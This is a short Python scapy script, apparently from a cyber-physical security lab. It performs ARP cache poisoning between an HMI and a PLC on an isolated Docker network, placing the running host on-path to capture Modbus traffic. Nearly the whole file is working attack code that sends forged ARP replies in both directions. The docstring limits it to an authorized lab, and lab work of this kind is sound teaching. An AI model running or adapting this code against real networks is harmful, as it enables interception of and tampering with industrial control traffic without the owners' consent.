"""Capped ARP-poison SMOKE TEST for the CPS MitM lab.

Purpose: prove ARP cache poisoning functions on this isolated Docker bridge
BEFORE the team writes the real attack. This is a throwaway de-risking check,
not the graded deliverable, and runs on an authorized, isolated lab network
only (172.30.0.0/24) -- never a real LAN.

It sends a bounded number of forged ARP replies so the HMI (172.30.0.10)
associates the PLC's IP (172.30.0.20) with THIS host's MAC and vice versa,
placing the attacker on-path. ip_forward is left as configured (we toggle it
manually during the test); without forwarding the link breaks, which itself
proves the attacker is intercepting.
"""
import time

from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp

HMI = "172.30.0.10"
PLC = "172.30.0.20"
ITERATIONS = 20
INTERVAL = 2  # seconds -> ~40s total, then exit


def poison(target_ip: str, spoof_ip: str, attacker_mac: str) -> None:
    # Forged ARP reply: tell target_ip that spoof_ip is at attacker_mac.
    pkt = Ether(src=attacker_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, psrc=spoof_ip, hwsrc=attacker_mac, pdst=target_ip
    )
    sendp(pkt, verbose=False)


def main() -> None:
    iface = conf.iface
    attacker_mac = get_if_hwaddr(iface)
    print(f"[smoke] iface={iface} mac={attacker_mac}")
    print(f"[smoke] poisoning {HMI} <-> {PLC} for {ITERATIONS} rounds")
    for i in range(1, ITERATIONS + 1):
        poison(HMI, PLC, attacker_mac)  # HMI now maps PLC's IP to attacker MAC
        poison(PLC, HMI, attacker_mac)  # PLC now maps HMI's IP to attacker MAC
        print(f"[smoke] round {i}/{ITERATIONS} sent")
        time.sleep(INTERVAL)
    print("[smoke] done. Check tcpdump for HMI<->PLC Modbus packets on this host.")


if __name__ == "__main__":
    main()
